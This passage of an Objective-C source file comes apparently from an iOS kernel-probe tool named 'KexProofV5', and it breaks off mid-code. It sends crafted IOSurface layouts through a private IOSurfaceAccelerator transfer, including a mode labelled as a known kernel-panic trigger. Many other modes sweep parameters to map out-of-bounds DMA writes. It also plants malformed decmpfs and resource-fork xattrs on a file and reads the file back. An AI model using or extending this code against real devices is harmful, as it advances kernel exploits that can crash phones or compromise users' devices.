// Sources/KPRebootIsolationModule.m
#import "KPRebootIsolationModule.h"
#import "KPLog.h"
#import "KPSoftSymbols.h"
#import <IOSurface/IOSurfaceRef.h>
#import <UIKit/UIKit.h>
#import <arpa/inet.h>
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <unistd.h>
#import <zlib.h>

@interface KPRebootIsolationModule ()
@property (nonatomic, assign) KPRebootIsolationMode mode;
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPRebootIsolationModule

- (instancetype)init {
    return [self initWithMode:KPRebootIsolationModeDecmpfs];
}

- (instancetype)initWithMode:(KPRebootIsolationMode)mode {
    self = [super init];
    if (self) {
        _mode = mode;
        _icon = @"exclamationmark.triangle";
        _section = KPTestSectionKernelProbes;
        switch (mode) {
            case KPRebootIsolationModeDecmpfs:
                _identifier = @"v5.iso.decmpfs";
                _title = @"Iso 1: decmpfs t4/7/8/11/12";
                _subtitle = @"Isolated safe-check: decmpfs type 4/7/8/11/12 open/pread";
                break;
            case KPRebootIsolationModeX420Lrg:
                _identifier = @"v5.iso.x420lrg";
                _title = @"Iso 2: IOSA x420Lrg";
                _subtitle = @"Primary dart-scaler DVA 0x10000014000 suspect (64x64 x420)";
                break;
            case KPRebootIsolationModeAuto420:
                _identifier = @"v5.iso.auto420";
                _title = @"Iso 3a: IOSA &420";
                _subtitle = @"Isolated 128x128 &420 auto-tile geometry + transfer";
                break;
            case KPRebootIsolationModeAuto422:
                _identifier = @"v5.iso.auto422";
                _title = @"Iso 3b: IOSA &422";
                _subtitle = @"Isolated 128x128 &422 auto-tile geometry + transfer";
                break;
            case KPRebootIsolationModeAutoA420:
                _identifier = @"v5.iso.autoa420";
                _title = @"Iso 3c: IOSA a420";
                _subtitle = @"Isolated 128x128 a420 auto-tile geometry + transfer";
                break;
            case KPRebootIsolationModeAutoW10:
                _identifier = @"v5.iso.autow10";
                _title = @"Iso 3d: IOSA &w10";
                _subtitle = @"Isolated 128x128 &w10 auto-tile geometry + transfer";
                break;
            case KPRebootIsolationModeAutoX420:
                _identifier = @"v5.iso.autox420";
                _title = @"Iso 3e: IOSA x420 [PANIC]";
                _subtitle = @"KNOWN dart-scaler reboot: 128x128 x420 unpadded (16KB) -> DVA write fault";
                break;
            case KPRebootIsolationModePosY:
                _identifier = @"v5.iso.posy";
                _title = @"Iso 4: IOSA posY";
                _subtitle = @"Isolated SourceRect/DestRect Y=16 H=64 check (64x64 BGRA)";
                break;
            case KPRebootIsolationModeAutoX420Geom:
                _identifier = @"v5.iso.autox420geom";
                _title = @"Iso 3e-0: x420 128 Geom";
                _subtitle = @"Safe read-only 128x128 x420 auto-tile geometry dump (no transfer)";
                break;
            case KPRebootIsolationModeAutoX420_64:
                _identifier = @"v5.iso.autox420_64";
                _title = @"Iso 3e-1: x420 64 Auto";
                _subtitle = @"Isolated 64x64 x420 auto-tile geometry + transfer";
                break;
            case KPRebootIsolationModeAutoX420Pad:
                _identifier = @"v5.iso.autox420pad";
                _title = @"Iso 3e-2: x420 128 Pad+Span";
                _subtitle = @"Safe 128x128 x420 (128KB padded) + full per-page DMA write span scan";
                break;
            case KPRebootIsolationModeAutoX420_256Pad:
                _identifier = @"v5.iso.autox420_256pad";
                _title = @"Iso 3e-3: x420 256 Pad+Span";
                _subtitle = @"Safe 256x256 x420 (256KB padded) + full per-page DMA write span scan";
                break;
            case KPRebootIsolationModeAutoX420UserPtr:
                _identifier = @"v5.iso.autox420_uptr";
                _title = @"Iso 3e-4: x420 UserPtr Pad";
                _subtitle = @"Safe 128x128 x420 backed by vm_allocate 128KB via IOSurfaceAddress";
                break;
            case KPRebootIsolationModeAutoX420_96Pad:
                _identifier = @"v5.iso.autox420_96pad";
                _title = @"Iso 3e-5: x420 96 Pad+Span";
                _subtitle = @"Safe 96x96 x420 (64KB padded) + full per-page DMA write span scan";
                break;
            case KPRebootIsolationModeAutoX420Tail:
                _identifier = @"v5.iso.autox420_tail";
                _title = @"Iso 3e-6: x420 128 TailDump";
                _subtitle = @"Safe 128x128 x420 (128KB padded) tail-byte hex dump + reverse xfer";
                break;
            case KPRebootIsolationModeAutoX420Layout:
                _identifier = @"v5.iso.autox420_layout";
                _title = @"Iso 3e-7: x420 128 LayoutDump";
                _subtitle = @"Safe 128x128 x420 gradient DMA interval map + PlaneInfo check";
                break;
            case KPRebootIsolationModeAutoX420_384Pad:
                _identifier = @"v5.iso.autox420_384pad";
                _title = @"Iso 3e-8: x420 384 Pad+Span";
                _subtitle = @"Safe 384x384 x420 (512KB padded) + full per-page DMA write span scan";
                break;
            case KPRebootIsolationModeAutoX420_512Pad:
                _identifier = @"v5.iso.autox420_512pad";
                _title = @"Iso 3e-9: x420 512 Pad+Span";
                _subtitle = @"Safe 512x512 x420 (512KB padded) + full per-page DMA write span scan";
                break;
            case KPRebootIsolationModeAutoX420Rect:
                _identifier = @"v5.iso.autox420_rect";
                _title = @"Iso 3e-10: x420 Rect 128x64/64x128";
                _subtitle = @"Safe 128x64 and 64x128 x420 (128KB padded) DMA span comparison";
                break;
            case KPRebootIsolationModeAutoX420_192Pad:
                _identifier = @"v5.iso.autox420_192pad";
                _title = @"Iso 3e-11: x420 192 Pad+Span";
                _subtitle = @"Safe 192x192 x420 (128KB padded) + full per-page DMA write span scan";
                break;
            case KPRebootIsolationModeAutoX420PlaneInfo:
                _identifier = @"v5.iso.autox420_pi";
                _title = @"Iso 3e-12: x420 PlaneInfo Dump";
                _subtitle = @"Safe 128x128 x420 with explicit PlaneInfo layout + interval dump";
                break;
            case KPRebootIsolationModeAutoX420_192Tail:
                _identifier = @"v5.iso.autox420_192tail";
                _title = @"Iso 3e-13: x420 192/320 Tail";
                _subtitle = @"Safe 192x192 & 320x320 x420 padded DMA interval + tail compare";
                break;
            case KPRebootIsolationModeAutoX420_256PlaneInfo:
                _identifier = @"v5.iso.autox420_256pi";
                _title = @"Iso 3e-14: x420 256 PlaneInfo";
                _subtitle = @"Safe 256x256 x420 PlaneInfo (128KB padded) DMA interval dump";
                break;
            case KPRebootIsolationModeAutoX420_192_320PlaneInfo:
                _identifier = @"v5.iso.autox420_192_320pi";
                _title = @"Iso 3e-15: x420 192/320 PlaneInfo";
                _subtitle = @"Safe 192x192 & 320x320 x420 PlaneInfo DMA interval + tail compare";
                break;
            case KPRebootIsolationModeAutoX420_SplitPlaneInfo:
                _identifier = @"v5.iso.autox420_splitpi";
                _title = @"Iso 3e-16: x420 Split/BPR PlaneInfo";
                _subtitle = @"Safe 128x128 x420 split-plane offset & bpr=256 DMA interval dump";
                break;
            case KPRebootIsolationModeAutoX420_Split192AndBpr:
                _identifier = @"v5.iso.autox420_split192";
                _title = @"Iso 3e-17: x420 Split192/BPR";
                _subtitle = @"Safe 192/160/128 split PlaneInfo + bpr padding tail dump";
                break;
            case KPRebootIsolationModeAutoX420_BprWidthCross:
                _identifier = @"v5.iso.autox420_bprcross";
                _title = @"Iso 3e-18: x420 BPR/Width Cross";
                _subtitle = @"Safe 128/192/256 asymmetric BPR PlaneInfo DMA span verification";
                break;
            case KPRebootIsolationModeAutoX420_PageBprSweep:
                _identifier = @"v5.iso.autox420_pagebpr";
                _title = @"Iso 3e-19: x420 Page/Tight BPR";
                _subtitle = @"Safe bpr=64, 16KB page-boundary overrun, and PlaneWidth mismatch";
                break;
            case KPRebootIsolationModeAutoX420_SurfPlaneBounds:
                _identifier = @"v5.iso.autox420_surfplane";
                _title = @"Iso 3e-20: x420 Surf/Plane Bounds";
                _subtitle = @"Safe kIOSurfaceWidth/Height vs PlaneInfo, DestRect, and UserPtr span";
                break;
            case KPRebootIsolationModeAutoX420_AllocTransform:
                _identifier = @"v5.iso.autox420_alloctrans";
                _title = @"Iso 3e-21: x420 Alloc/Transform";
                _subtitle = @"Safe 32KB/48KB AllocSize, p1 edge/overlap, and DestRect row scan";
                break;
            case KPRebootIsolationModeAutoX420_NeighborStride:
                _identifier = @"v5.iso.autox420_neighbor";
                _title = @"Iso 3e-22: x420 Neighbor/Stride";
                _subtitle = @"Safe 0x00/0xff overlap order, UserPtr page2 span, and 256-wide stride";
                break;
            case KPRebootIsolationModeAutoX420_DmaWriteOrder:
                _identifier = @"v5.iso.autox420_order";
                _title = @"Iso 3e-23: x420 Order/Blit/Width";
                _subtitle = @"Safe chroma-fill write-order, Blit/Swap APIs, and 64/384-wide spans";
                break;
            case KPRebootIsolationModeAutoX420_HeightSwapProt:
                _identifier = @"v5.iso.autox420_hsp";
                _title = @"Iso 3e-24: x420 Height/Swap/Prot";
                _subtitle = @"Safe h=2/4/16 tail span, RO page-2 UserPtr, Transform x420, and Swap opts";
                break;
            case KPRebootIsolationModeAutoX420_PostProtBoundary:
                _identifier = @"v5.iso.autox420_postprot";
                _title = @"Iso 3e-25: x420 PostProt/HeightEdge";
                _subtitle = @"Safe h=6/8/10 edge, bpr=256 stride vs width, and post-create RO page-2 UserPtr";
                break;
            case KPRebootIsolationModeAutoX420_MinHeightAndStride:
                _identifier = @"v5.iso.autox420_mhstride";
                _title = @"Iso 3e-26: x420 MinHeight/Stride";
                _subtitle = @"Safe h=12/14 edge, bpr=192/256 stride detail, and post-create RO plane bounds";
                break;
            case KPRebootIsolationModeAutoX420_StrideAndAlias:
                _identifier = @"v5.iso.autox420_stridealias";
                _title = @"Iso 3e-27: x420 Stride/Alias";
                _subtitle = @"Safe h=15 edge, bpr=160/224/512 formula check, and CoW/share alias UserPtr";
                break;
            case KPRebootIsolationModeAutoX420_WidthMinAndAliasLifecycle:
                _identifier = @"v5.iso.autox420_widthalias";
                _title = @"Iso 3e-28: x420 Width/Unmap";
                _subtitle = @"Safe w=32/64/130/h=17 bounds and UserPtr VA-unmap shared alias check";
                break;
            case KPRebootIsolationModeAutoX420_WidthEdgeAndAliasRelease:
                _identifier = @"v5.iso.autox420_widthedge";
                _title = @"Iso 3e-29: x420 WidthEdge/Release";
                _subtitle = @"Safe w=48/62/64/bpr68 bounds and UserPtr unmap+RO alias retention";
                break;
            case KPRebootIsolationModeAutoX420_WidthFloorAndAliasSource:
                _identifier = @"v5.iso.autox420_widthfloor";
                _title = @"Iso 3e-30: x420 WidthFloor/AliasSrc";
                _subtitle = @"Safe w=32/48/60/64 valid-plane floor, UserPtr src-unmap, and VA recheck";
                break;
            case KPRebootIsolationModeAutoX420_AliasBoundary:
                _identifier = @"v5.iso.autox420_aliasbound";
                _title = @"Iso 3e-31: x420 AliasBound/Reuse";
                _subtitle = @"Safe w=32/64 bpr-floor, fixed-VA reuse after unmap, and prot-none tail";
                break;
            case KPRebootIsolationModeAutoX420_PageEdgeAndAliasProt:
                _identifier = @"v5.iso.autox420_pageedge";
                _title = @"Iso 3e-32: x420 AliasProt";
                _subtitle = @"Safe w=16/24 bpr-floor and full-surface VM_PROT_NONE dst/src alias check";
                break;
            case KPRebootIsolationModeAutoX420_PageEndGuard:
                _identifier = @"v5.iso.autox420_pageendguard";
                _title = @"Iso 3e-33: x420 PageEndGuard";
                _subtitle = @"Page-end p1Off=16128/15872 DART boundary probe (may panic scaler)";
                break;
            case KPRebootIsolationModeAutoX420_WidthStepAndDARTWindow:
                _identifier = @"v5.iso.autox420_widthstep";
                _title = @"Iso 3e-34: x420 WidthStep/DART";
                _subtitle = @"Safe w=26/28/30/32 floor, 32KB p1end page-cross, Transform/Blit/Swap";
                break;
            case KPRebootIsolationModeAutoX420_LargeWidthOOB:
                _identifier = @"v5.iso.autox420_largewidth";
                _title = @"Iso 3e-35: x420 LargeWidth/BPR";
                _subtitle = @"Safe w=128..4096 bpr=w scaling + VM_PROT_NONE page-cross alias checks";
                break;
            case KPRebootIsolationModeAutoX420_UpscaleAndMaxWidth:
                _identifier = @"v5.iso.autox420_upscale";
                _title = @"Iso 3e-36: x420 Upscale/MaxWidth";
                _subtitle = @"64x64 upscale cutoff (w=576..768) + 512x64 src large-width & alias checks";
                break;
            case KPRebootIsolationModeAutoX420_MaxDestWidthAndAlias:
                _identifier = @"v5.iso.autox420_maxdest";
                _title = @"Iso 3e-37: x420 MaxDest/Alias";
                _subtitle = @"1024x64 max-width cutoff (w=4160..8192), h=32/odd513, +4KB VM_PROT_NONE alias";
                break;
            case KPRebootIsolationModeAutoX420_UpperDestAndMinHeight:
                _identifier = @"v5.iso.autox420_upperdest";
                _title = @"Iso 3e-38: x420 UpperDest/MinH";
                _subtitle = @"2048x64/4096x64 w=12288..32768 max-dest cutoff, h=2 min height, +8KB VM_PROT_NONE alias";
                break;
            case KPRebootIsolationModeAutoX420_MinHeightAndUpperCutoff:
                _identifier = @"v5.iso.autox420_minhcutoff";
                _title = @"Iso 3e-39: x420 MinH/UpperCutoff";
                _subtitle = @"x420 h=4/6/8 floor, w=40960/65536 upper dest cutoff, p1-end VM_PROT_NONE alias";
                break;
            case KPRebootIsolationModeAutoX420_HeightFloorAndMaxWidth:
                _identifier = @"v5.iso.autox420_hfloormaxw";
                _title = @"Iso 3e-40: x420 HFloor/MaxWidth";
                _subtitle = @"x420 h=10/12/14 + src16->h8 downscale check, 8192->36864 width cap, +32KB alias";
                break;
            case KPRebootIsolationModeAutoX420_DestWidthCapAndDARTWindow:
                _identifier = @"v5.iso.autox420_wcapdart";
                _title = @"Iso 3e-41: x420 WidthCap/Contig";
                _subtitle = @"x420 8192->49152/65536 width cap, p1Off==p0Sz contig, bpr=w+64, +32KB prot";
                break;
            case KPRebootIsolationModeAutoX420_MaxDestAndStrideFormula:
                _identifier = @"v5.iso.autox420_stride0";
                _title = @"Iso 3e-42: x420 MaxDest/Stride0";
                _subtitle = @"x420 16384->65536/73728/81920 cap + bpr=2w/3w stride formula check";
                break;
            case KPRebootIsolationModeAutoX420_WidthAbortAndSourceBounds:
                _identifier = @"v5.iso.autox420_abortbounds";
                _title = @"Iso 3e-43: x420 Abort/Bounds";
                _subtitle = @"x420 65600/69632/73728(b2w) abort threshold, h4, rev-planes, p0-tail prot";
                break;
            case KPRebootIsolationModeAutoX420_WidthCutoffAndWriteCap:
                _identifier = @"v5.iso.autox420_wcutoff";
                _title = @"Iso 3e-44: x420 WidthCutoff/Cap";
                _subtitle = @"x420 65664/66560/67584 abort threshold, 65600(b2w) row cap, RO-tail, same-off";
                break;
            case KPRebootIsolationModeAutoX420_ExactCutoffAndBprControl:
                _identifier = @"v5.iso.autox420_exactedge";
                _title = @"Iso 3e-45: x420 ExactEdge/B2W";
                _subtitle = @"x420 65792/66048/66304 exact abort edge, 65536/65664(b2w), dual-tail prot";
                break;
            case KPRebootIsolationModeAutoX420_EdgeStepAndOddBpr:
                _identifier = @"v5.iso.autox420_edgestep";
                _title = @"Iso 3e-46: x420 EdgeStep/OddBPR";
                _subtitle = @"x420 65696/65728/65760 abort step, 65664(h8)/65792(b2w), and bpr=w+128 stride";
                break;
            case KPRebootIsolationModeAutoX420_Sub32EdgeAndAlign:
                _identifier = @"v5.iso.autox420_sub32";
                _title = @"Iso 3e-47: x420 Sub32/Align";
                _subtitle = @"x420 65764/65776/65788 abort step, 65792(p0Off=256/h2), and 65664(bpr=131584)";
                break;
            case KPRebootIsolationModeAutoX420_ByteEdgeAndOffAlign:
                _identifier = @"v5.iso.autox420_byteedge";
                _title = @"Iso 3e-48: x420 ByteEdge/OffAlign";
                _subtitle = @"x420 65762 edge, 65760/65764 b2w, 65664(p0Off=64/256), and 65536(h2)";
                break;
            case KPRebootIsolationModeAutoX420_CapAndOffsetControl:
                _identifier = @"v5.iso.autox420_capctrl";
                _title = @"Iso 3e-49: x420 Cap/OffCtrl";
                _subtitle = @"x420 65664(o0 ctrl), 65760(o64/h4/8192src), 65761 odd, and 65762(b2w)";
                break;
            case KPRebootIsolationModeAutoX420_BprAndAlignEdge:
                _identifier = @"v5.iso.autox420_bpralign";
                _title = @"Iso 3e-50: x420 Bpr/AlignEdge";
                _subtitle = @"x420 65762(b65764/b98304), 65763(b2w), 65764(b2w o64), and 65760(o256/b131584 o64)";
                break;
            case KPRebootIsolationModeAutoX420_Width65762And65764Matrix:
                _identifier = @"v5.iso.autox420_65762_64";
                _title = @"Iso 3e-51: x420 65762/65764";
                _subtitle = @"x420 65764(b131584/b65792/h4), 65763(b65764), 65760(b65762), and 65762(h4 b65764)";
                break;
            case KPRebootIsolationModeAutoX420_Width65764PlaneAndBpr:
                _identifier = @"v5.iso.autox420_65764_plane";
                _title = @"Iso 3e-52: x420 65764 Plane/BPR";
                _subtitle = @"x420 65765/65766(b65768), 65764(b98304/p1w32881/asym_bpr), and 65762(p1w32882)";
                break;
            case KPRebootIsolationModeAutoX420_Width65764ScaleAndStep:
                _identifier = @"v5.iso.autox420_65764_scale";
                _title = @"Iso 3e-53: x420 65764 Scale/Step";
                _subtitle = @"32768src->65536/65764, 65763(b131528), 65764(b131584 o64), and 65768/65796 step";
                break;
            case KPRebootIsolationModeAutoX420_Width65764SrcAndWindow:
                _identifier = @"v5.iso.autox420_65764_srcwin";
                _title = @"Iso 3e-54: x420 65764 Src/Window";
                _subtitle = @"65763/65764 o64/o256 window, 32768/65536 src->65763/65764, and p1Off=64";
                break;
            case KPRebootIsolationModeAutoX420_Width65764SrcAndP1Off:
                _identifier = @"v5.iso.autox420_65764_srcp1";
                _title = @"Iso 3e-55: x420 Src/P1Off Sweep";
                _subtitle = @"32768src->65538/65762, 24576/8224src->65763/65764, and p1Off=1088";
                break;
            case KPRebootIsolationModeAutoX420_Width65764SrcStepControl:
                _identifier = @"v5.iso.autox420_65764_srcstep";
                _title = @"Iso 3e-56: x420 SrcStep/P1Off";
                _subtitle = @"16385/32767/49152src->65764 o64, 16384 ctrl, and p1Off=128/512";
                break;
        }
    }
    return self;
}

- (NSArray<NSString *> *)modifiedRunsInBuffer:(const uint8_t *)buf length:(size_t)len {
    NSMutableArray<NSString *> *runs = [NSMutableArray array];
    if (!buf || len == 0) return runs;
    size_t rStart = SIZE_MAX;
    for (size_t idx = 0; idx < len; idx++) {
        BOOL mod = (buf[idx] != 0x11);
        if (mod && rStart == SIZE_MAX) rStart = idx;
        else if (!mod && rStart != SIZE_MAX) {
            if (runs.count < 16) [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, idx - 1, idx - rStart]];
            rStart = SIZE_MAX;
        }
    }
    if (rStart != SIZE_MAX && runs.count < 16) {
        [runs addObject:[NSString stringWithFormat:@"%zu..%zu(%zu)", rStart, len - 1, len - rStart]];
    }
    return runs;
}

- (BOOL)excludedFromRunAll {
    return YES;
}

- (void)runDecmpfsIntoReport:(NSMutableString *)report {
    NSString *dcPath = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_iso_dc_%d.bin", getpid()]];
    uint8_t rawBlk[4096];
    for (size_t bi = 0; bi < sizeof(rawBlk); bi++) rawBlk[bi] = (uint8_t)(0x41 + (bi & 0x1f));
    uLongf cmpLen = compressBound((uLong)sizeof(rawBlk));
    uint8_t *cmpBuf = (uint8_t *)malloc(cmpLen);
    if (cmpBuf && compress2(cmpBuf, &cmpLen, rawBlk, sizeof(rawBlk), Z_BEST_COMPRESSION) == Z_OK && cmpLen > 0) {
        struct { const char *tag; uint32_t decType; uint32_t offLE; BOOL closeBeforeChf; BOOL raw4; uint8_t rawFlag; } rsrcCases[4] = {
            { "decmpfs:t4off8", 4U, 8U, NO, NO, 0xff },
            { "decmpfs:t4cls",  4U, 12U, YES, NO, 0xff },
            { "decmpfs:t8",     8U, 12U, NO, YES, 0x06 },
            { "decmpfs:t12",    12U, 12U, NO, YES, 0x0f }
        };
        for (size_t ci = 0; ci < 4; ci++) {
            NSString *step = [NSString stringWithUTF8String:rsrcCases[ci].tag];
            [KPLog.shared setBreadcrumb:step];
            int fd = open(dcPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
            int opErr = -1, rdErr = -1;
            ssize_t rdRc = -1;
            uint8_t b0 = 0;
            if (fd >= 0) {
                uint64_t claimSz = (uint64_t)sizeof(rawBlk);
                uint8_t hdr4[16];
                memcpy(hdr4 + 0, "fpmc", 4);
                memcpy(hdr4 + 4, &rsrcCases[ci].decType, 4);
                memcpy(hdr4 + 8, &claimSz, 8);
                uint32_t chunkLen = rsrcCases[ci].raw4 ? (uint32_t)(1 + sizeof(rawBlk)) : (uint32_t)cmpLen;
                uint32_t dataRecLen = (uint32_t)(12 + chunkLen);
                uint32_t dataTotalLen = 4U + dataRecLen;
                size_t mapOff = 256 + dataTotalLen;
                size_t rsrcSz = mapOff + 50;
                uint8_t *rsrc = (uint8_t *)calloc(1, rsrcSz);
                if (rsrc) {
                    uint32_t dataOffBE = htonl(256), mapOffBE = htonl((uint32_t)mapOff);
                    uint32_t dataLenBE = htonl(dataTotalLen), mapLenBE = htonl(50);
                    memcpy(rsrc + 0, &dataOffBE, 4);
                    memcpy(rsrc + 4, &mapOffBE, 4);
                    memcpy(rsrc + 8, &dataLenBE, 4);
                    memcpy(rsrc + 12, &mapLenBE, 4);
                    uint32_t recLenBE = htonl(dataRecLen);
                    memcpy(rsrc + 256, &recLenBE, 4);
                    uint32_t nBlkLE = 1, offLE = rsrcCases[ci].offLE, lenLE = chunkLen;
                    memcpy(rsrc + 260, &nBlkLE, 4);
                    memcpy(rsrc + 264, &offLE, 4);
                    memcpy(rsrc + 268, &lenLE, 4);
                    if (rsrcCases[ci].raw4) {
                        rsrc[272] = rsrcCases[ci].rawFlag;
                        memcpy(rsrc + 273, rawBlk, sizeof(rawBlk));
                    } else {
                        memcpy(rsrc + 272, cmpBuf, chunkLen);
                    }
                    uint8_t *rmap = rsrc + mapOff;
                    memcpy(rmap, rsrc, 16);
                    uint16_t typeOffBE = htons(28), nameOffBE = htons(50), zero16 = 0;
                    uint16_t refOffBE = htons(10), resIdBE = htons(1), noNameBE = htons(0xffff);
                    memcpy(rmap + 24, &typeOffBE, 2);
                    memcpy(rmap + 26, &nameOffBE, 2);
                    memcpy(rmap + 28, &zero16, 2);
                    memcpy(rmap + 30, "cmpf", 4);
                    memcpy(rmap + 34, &zero16, 2);
                    memcpy(rmap + 36, &refOffBE, 2);
                    memcpy(rmap + 38, &resIdBE, 2);
                    memcpy(rmap + 40, &noNameBE, 2);
                    int rXa = fsetxattr(fd, "com.apple.decmpfs", hdr4, sizeof(hdr4), 0, 0);
                    int rRf = fsetxattr(fd, "com.apple.ResourceFork", rsrc, rsrcSz, 0, 0);
                    if (rsrcCases[ci].closeBeforeChf) {
                        close(fd);
                        fd = -1;
                    }
                    int rCf = chflags(dcPath.fileSystemRepresentation, 0x00000020U);
                    if (rXa == 0 && rRf == 0 && rCf == 0) {
                        errno = 0;
                        int rfd = open(dcPath.fileSystemRepresentation, O_RDONLY);
                        opErr = (rfd >= 0) ? 0 : errno;
                        if (rfd >= 0) {
                            errno = 0;
                            rdRc = pread(rfd, &b0, 1, 0);
                            rdErr = (rdRc >= 0) ? 0 : errno;
                            close(rfd);
                        }
                    }
                    chflags(dcPath.fileSystemRepresentation, 0);
                    free(rsrc);
                }
                if (fd >= 0) close(fd);
                unlink(dcPath.fileSystemRepresentation);
            }
            NSString *line = [NSString stringWithFormat:@"  %@ -> op=%d rd=%zd(e=%d,b0=0x%02x)", step, opErr, rdRc, rdErr, b0];
            [KPLog.shared append:line];
            [report appendFormat:@"%@\n", line];
        }
    }
    if (cmpBuf) free(cmpBuf);

    for (int it = 0; it < 2; it++) {
        NSString *step = (it == 0) ? @"decmpfs:t7" : @"decmpfs:t11";
        [KPLog.shared setBreadcrumb:step];
        int iFd = open(dcPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
        int opErr = -1, rdErr = -1;
        ssize_t rdRc = -1;
        uint8_t b0 = 0;
        if (iFd >= 0) {
            uint8_t iDec[20] = {
                'f','p','m','c', (uint8_t)(it == 0 ? 7 : 11),0,0,0, 3,0,0,0, 0,0,0,0,
                (uint8_t)(it == 0 ? 0x06 : 0x0f), 'K', 'P', '5'
            };
            if (fsetxattr(iFd, "com.apple.decmpfs", iDec, sizeof(iDec), 0, 0) == 0) {
                close(iFd);
                iFd = -1;
                chflags(dcPath.fileSystemRepresentation, 0x00000020U);
                errno = 0;
                int rI = open(dcPath.fileSystemRepresentation, O_RDONLY);
                opErr = (rI >= 0) ? 0 : errno;
                if (rI >= 0) {
                    errno = 0;
                    rdRc = pread(rI, &b0, 1, 0);
                    rdErr = (rdRc >= 0) ? 0 : errno;
                    close(rI);
                }
                chflags(dcPath.fileSystemRepresentation, 0);
            }
            if (iFd >= 0) close(iFd);
            unlink(dcPath.fileSystemRepresentation);
        }
        NSString *line = [NSString stringWithFormat:@"  %@ -> op=%d rd=%zd(e=%d,b0=0x%02x)", step, opErr, rdRc, rdErr, b0];
        [KPLog.shared append:line];
        [report appendFormat:@"%@\n", line];
    }
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    NSString *ver = [NSBundle.mainBundle objectForInfoDictionaryKey:@"CFBundleShortVersionString"] ?: @"5.0.125";
    [report appendFormat:@"=== KexProofV5 · %@ (v%@) ===\n", self.title, ver];
    [report appendFormat:@"iOS %@ uid=%d\n", UIDevice.currentDevice.systemVersion, getuid()];

    if (self.mode == KPRebootIsolationModeDecmpfs) {
        [self runDecmpfsIntoReport:report];
        [KPLog.shared clearBreadcrumb];
        [report appendString:@"\nVERDICT: ISO_DECMPFS_COMPLETE\n"];
        return report;
    }

    void *isaFw = dlopen("/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator", RTLD_LAZY);
    typedef kern_return_t (*KPISACreateFn)(CFAllocatorRef, CFDictionaryRef, CFTypeRef *);
    typedef kern_return_t (*KPISATransferFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *);
    KPISACreateFn fCreate = isaFw ? (KPISACreateFn)dlsym(isaFw, "IOSurfaceAcceleratorCreate") : NULL;
    KPISATransferFn fTransfer = isaFw ? (KPISATransferFn)dlsym(isaFw, "IOSurfaceAcceleratorTransferSurface") : NULL;
    CFTypeRef accel = NULL;
    if (fCreate) fCreate(kCFAllocatorDefault, NULL, &accel);

    NSDictionary *bgra64Props = @{
        (__bridge NSString *)kIOSurfaceWidth: @64,
        (__bridge NSString *)kIOSurfaceHeight: @64,
        (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
    };
    IOSurfaceRef liveSurf = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
    if (liveSurf && IOSurfaceLock(liveSurf, 0, NULL) == KERN_SUCCESS) {
        void *lb = IOSurfaceGetBaseAddress(liveSurf);
        if (lb) memset(lb, 0x5a, 64 * 64 * 4);
        IOSurfaceUnlock(liveSurf, 0, NULL);
    }

    if (accel && fTransfer && liveSurf) {
        if (self.mode == KPRebootIsolationModeX420Lrg) {
            [KPLog.shared setBreadcrumb:@"iosa:x420Lrg"];
            kern_return_t x420LrgKr = (kern_return_t)0xe00002c7;
            uint8_t b0 = 0, b8k = 0, b32k = 0;
            IOSurfaceRef xLrg = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                (__bridge NSString *)kIOSurfaceWidth: @64,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'x420'),
                (__bridge NSString *)kIOSurfaceAllocSize: @65536,
                @"IOSurfacePlaneInfo": @[
                    @{
                        @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64,
                        @"IOSurfacePlaneBytesPerRow": @128, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @8192,
                        @"IOSurfacePlaneBytesPerCompressedTileHeader": @4,
                        @"IOSurfacePlaneCompressedTileDataOffset": @32768,
                        @"IOSurfacePlaneCompressedTileDataSize": @8192,
                        @"IOSurfacePlaneCompressedTileHeaderSize": @512,
                        @"IOSurfacePlaneWidthInCompressedTiles": @4,
                        @"IOSurfacePlaneHeightInCompressedTiles": @4
                    },
                    @{
                        @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32,
                        @"IOSurfacePlaneBytesPerRow": @128, @"IOSurfacePlaneOffset": @8192, @"IOSurfacePlaneSize": @4096
                    }
                ]
            });
            if (xLrg) {
                if (IOSurfaceLock(xLrg, 0, NULL) == KERN_SUCCESS) {
                    void *xb = IOSurfaceGetBaseAddress(xLrg);
                    if (xb) memset(xb, 0x11, 65536);
                    IOSurfaceUnlock(xLrg, 0, NULL);
                }
                @try { x420LrgKr = fTransfer(accel, liveSurf, xLrg, NULL, NULL, NULL, NULL); }
                @catch (NSException *ex) { (void)ex; x420LrgKr = (kern_return_t)0xe00002bc; }
                if (IOSurfaceLock(xLrg, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                    const uint8_t *xb = (const uint8_t *)IOSurfaceGetBaseAddress(xLrg);
                    if (xb) { b0 = xb[0]; b8k = xb[8192]; b32k = xb[32768]; }
                    IOSurfaceUnlock(xLrg, kIOSurfaceLockReadOnly, NULL);
                }
                CFRelease(xLrg);
            } else {
                x420LrgKr = (kern_return_t)0xe00002bd;
            }
            NSString *xLine = [NSString stringWithFormat:@"  iosa:x420Lrg -> kr=0x%x(b0=0x%02x,b8k=0x%02x,b32k=0x%02x)",
                               (unsigned)x420LrgKr, b0, b8k, b32k];
            [KPLog.shared append:xLine];
            [report appendFormat:@"%@\n", xLine];
        } else if (self.mode == KPRebootIsolationModeAuto420 ||
                   self.mode == KPRebootIsolationModeAuto422 ||
